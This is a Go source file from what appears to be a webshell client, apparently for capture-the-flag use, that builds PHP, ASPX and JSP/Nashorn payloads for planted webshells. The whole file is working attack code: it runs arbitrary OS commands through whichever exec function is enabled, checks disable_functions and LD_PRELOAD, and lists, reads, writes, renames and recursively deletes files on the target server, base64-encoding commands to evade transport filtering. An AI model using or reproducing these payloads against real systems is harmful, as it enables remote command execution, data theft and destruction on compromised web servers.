package webshell

import (
	"encoding/base64"
	"fmt"
	"strings"
)

func phpB64(s string) string { return base64.StdEncoding.EncodeToString([]byte(s)) }

// phpProbeCode echoes a sentinel proving code execution. The sentinel is
// base64-encoded in the request so reflected request bodies cannot fake a hit.
func phpProbeCode(sentinel string) string {
	return "echo base64_decode('" + phpB64(sentinel) + "');"
}

// phpInfoCode collects function availability and hardening details.
func phpInfoCode() string {
	return `$df=(string)ini_get('disable_functions');$fs=array();foreach(array('shell_exec','system','passthru','exec','popen','proc_open','file_get_contents','file_put_contents','fopen','scandir','unlink','mkdir','rename','base64_decode','openssl_decrypt','eval') as $f){if(function_exists($f)){$fs[]=$f;}}echo 'CTFP_JSON:'.json_encode(array('functions'=>$fs,'disable_functions'=>$df,'ld_preload'=>(string)getenv('LD_PRELOAD'),'platform'=>(strncasecmp(PHP_OS,'WIN',3)===0?'windows':(stripos(PHP_OS,'darwin')!==false?'darwin':'linux'))));`
}

// phpExecCode generates PHP that runs cmd with the first available exec
// function and prints combined stdout/stderr. The command is base64 encoded so
// arbitrary quotes/newlines survive transport encoders.
func phpExecCode(cmd string) string {
	b := phpB64(cmd)
	return `$c=base64_decode('` + b + `');$f='';foreach(array('shell_exec','system','passthru','exec','popen','proc_open') as $x){if(function_exists($x)){$f=$x;break;}}if($f===''){echo 'CTFP_ERR:disable_functions 禁用了命令执行函数';exit;}$cmd=$c.' 2>&1';` +
		`if($f==='shell_exec'){$o=@shell_exec($cmd);echo $o===null?'':$o;}` +
		`elseif($f==='system'){@system($cmd);}` +
		`elseif($f==='passthru'){@passthru($cmd);}` +
		`elseif($f==='exec'){$o=array();@exec($cmd,$o);echo implode("\n",$o);}` +
		`elseif($f==='popen'){$h=@popen($cmd,'r');if($h){while(!feof($h)){echo fread($h,8192);}pclose($h);}}` +
		`elseif($f==='proc_open'){$d=array(1=>array('pipe','w'),2=>array('pipe','w'));$p=@proc_open($cmd,$d,$pipes);if(is_resource($p)){echo stream_get_contents($pipes[1]);echo stream_get_contents($pipes[2]);fclose($pipes[1]);fclose($pipes[2]);proc_close($p);}}`
}

func phpListCode(dir string) string {
	b := phpB64(dir)
	return `$d=base64_decode('` + b + `');$d=rtrim($d,'/\\');if($d===''){$d='/';}` +
		`$r=@scandir($d);if($r===false){echo 'CTFP_ERR:无法列出目录 '.$d;exit;}` +
		`$a=array();foreach($r as $n){if($n==='.'||$n==='..')continue;$p=$d.DIRECTORY_SEPARATOR.$n;$st=@stat($p);if($st===false)continue;$a[]=array('name'=>$n,'size'=>(int)$st['size'],'is_dir'=>@is_dir($p),'mod_time'=>date('c',(int)$st['mtime']));}` +
		`echo 'CTFP_JSON:'.json_encode($a,JSON_UNESCAPED_UNICODE|JSON_UNESCAPED_SLASHES);`
}

func phpReadCode(path string, offset, max int64) string {
	return fmt.Sprintf(`$p=base64_decode('%s');$o=(int)%d;$m=(int)%d;if(!@is_file($p)){echo 'CTFP_ERR:文件不存在或不是普通文件';exit;}$s=@filesize($p);$h=@fopen($p,'rb');if(!$h){echo 'CTFP_ERR:无法打开文件';exit;}if($o>0){@fseek($h,$o);}$data=@fread($h,$m);if($data===false){$data='';}fclose($h);echo 'CTFP_JSON:'.json_encode(array('data'=>base64_encode($data),'truncated'=>($o+strlen($data)<$s)));`,
		phpB64(path), offset, max)
}

func phpWriteCode(path string, data []byte, appendMode bool) string {
	a := 0
	if appendMode {
		a = 1
	}
	return fmt.Sprintf(`$p=base64_decode('%s');$data=base64_decode('%s');$flags=%d?FILE_APPEND:0;$n=@file_put_contents($p,$data,$flags);if($n===false){echo 'CTFP_ERR:写入文件失败';exit;}echo 'CTFP_INT:'.$n;`,
		phpB64(path), base64.StdEncoding.EncodeToString(data), a)
}

func phpMkdirCode(path string) string {
	return `$p=base64_decode('` + phpB64(path) + `');if(@mkdir($p,0777,true)||@is_dir($p)){echo 'CTFP_OK';}else{echo 'CTFP_ERR:创建目录失败';}`
}

func phpRenameCode(src, dst string) string {
	return `$a=base64_decode('` + phpB64(src) + `');$b=base64_decode('` + phpB64(dst) + `');if(@rename($a,$b)){echo 'CTFP_OK';}else{echo 'CTFP_ERR:重命名失败';}`
}

func phpDeleteCode(path string) string {
	return `$p=base64_decode('` + phpB64(path) + `');` +
		`$del=function($x) use (&$del){if(@is_dir($x)&&!@is_link($x)){$r=@scandir($x);if($r!==false){foreach($r as $n){if($n!=='.'&&$n!=='..'){if(!$del($x.DIRECTORY_SEPARATOR.$n)){return false;}}}}return @rmdir($x);}return @unlink($x);};` +
		`if(!@file_exists($p)&&!@is_link($p)){echo 'CTFP_ERR:路径不存在';exit;}if($del($p)){echo 'CTFP_OK';}else{echo 'CTFP_ERR:删除失败';}`
}

// aspxExecCode builds JScript.NET for AntSword ASPX shells.
func aspxExecCode(cmd string) string {
	b := base64.StdEncoding.EncodeToString([]byte(cmd))
	return `var __c=System.Text.Encoding.UTF8.GetString(System.Convert.FromBase64String("` + b + `"));` +
		`var c=new System.Diagnostics.ProcessStartInfo("cmd.exe");` +
		`c.Arguments="/c "+__c;c.UseShellExecute=false;c.RedirectStandardOutput=true;c.RedirectStandardError=true;c.CreateNoWindow=true;` +
		`var e=new System.Diagnostics.Process();e.StartInfo=c;e.Start();` +
		`var o=e.StandardOutput.ReadToEnd()+e.StandardError.ReadToEnd();e.WaitForExit();Response.Write(o);`
}

func aspxProbeCode(sentinel string) string {
	return `Response.Write(System.Text.Encoding.UTF8.GetString(System.Convert.FromBase64String("` + base64.StdEncoding.EncodeToString([]byte(sentinel)) + `")));`
}

// jspjsExecCode builds Nashorn/JSPJS JavaScript that runs a command via
// java.lang.Runtime and writes combined output to the HTTP response.
func jspjsExecCode(cmd string) string {
	b := base64.StdEncoding.EncodeToString([]byte(cmd))
	return `var __b64=function(s){try{return new java.lang.String(new Packages.sun.misc.BASE64Decoder().decodeBuffer(s),"UTF-8");}catch(e){return new java.lang.String(java.util.Base64.getDecoder().decode(s),"UTF-8");}};` +
		`var __c=__b64("` + b + `");var __w=java.lang.System.getProperty("os.name").toLowerCase().indexOf("win")==0;` +
		`var __a=__w?["cmd.exe","/c",__c]:["/bin/sh","-c",__c];` +
		`var __p=java.lang.Runtime.getRuntime().exec(__a);var __sb=new java.lang.StringBuilder();` +
		`var __br=new java.io.BufferedReader(new java.io.InputStreamReader(__p.getInputStream(),"UTF-8"));var __l;` +
		`while((__l=__br.readLine())!=null){__sb.append(__l).append("\n");}` +
		`var __er=new java.io.BufferedReader(new java.io.InputStreamReader(__p.getErrorStream(),"UTF-8"));` +
		`while((__l=__er.readLine())!=null){__sb.append(__l).append("\n");}` +
		`__p.waitFor();response.getWriter().print(__sb.toString());`
}

func jspjsProbeCode(sentinel string) string {
	return `response.getWriter().print(new java.lang.String(java.util.Base64.getDecoder().decode("` + base64.StdEncoding.EncodeToString([]byte(sentinel)) + `"),"UTF-8"));`
}

// jspEncExecCode is the jspenc variant of jspjsExecCode: output is written to
// the shell-provided __out PrintWriter so the JSP can encrypt the response.
func jspEncExecCode(cmd string) string {
	return strings.Replace(jspjsExecCode(cmd), "response.getWriter().print(__sb.toString());", "__out.print(__sb.toString());", 1)
}

func jspEncProbeCode(sentinel string) string {
	return `__out.print(new java.lang.String(java.util.Base64.getDecoder().decode("` + base64.StdEncoding.EncodeToString([]byte(sentinel)) + `"),"UTF-8"));`
}

// aspxWriteCode writes bytes to a file through JScript.NET (no shell needed).
func aspxWriteCode(path string, data []byte, appendMode bool) string {
	pb := base64.StdEncoding.EncodeToString([]byte(path))
	db := base64.StdEncoding.EncodeToString(data)
	mode := "Create"
	if appendMode {
		mode = "Append"
	}
	return `var __p=System.Text.Encoding.UTF8.GetString(System.Convert.FromBase64String("` + pb + `"));` +
		`var __d=System.Convert.FromBase64String("` + db + `");` +
		`var __fs=new System.IO.FileStream(__p,System.IO.FileMode.` + mode + `,System.IO.FileAccess.Write);` +
		`__fs.Write(__d,0,__d.Length);__fs.Close();Response.Write("CTFP_INT:"+__d.Length);`
}

// jspjsWriteCode writes bytes to a file through Java inside JSPJS (Nashorn/Rhino).
func jspjsWriteCode(path string, data []byte, appendMode bool) string {
	pb := base64.StdEncoding.EncodeToString([]byte(path))
	db := base64.StdEncoding.EncodeToString(data)
	app := "false"
	if appendMode {
		app = "true"
	}
	return `var __bd=function(s){try{return new Packages.sun.misc.BASE64Decoder().decodeBuffer(s);}catch(e){return java.util.Base64.getDecoder().decode(s);}};` +
		`var __p=new java.lang.String(__bd("` + pb + `"),"UTF-8");` +
		`var __d=__bd("` + db + `");` +
		`var __f=new java.io.FileOutputStream(__p,` + app + `);__f.write(__d);__f.close();` +
		`response.getWriter().print("CTFP_INT:"+__d.length);`
}

// jspEncWriteCode is the jspenc variant writing output to the shell's __out.
func jspEncWriteCode(path string, data []byte, appendMode bool) string {
	code := jspjsWriteCode(path, data, appendMode)
	return strings.Replace(code, `response.getWriter().print("CTFP_INT:"+__d.length);`, `__out.print("CTFP_INT:"+__d.length);`, 1)
}
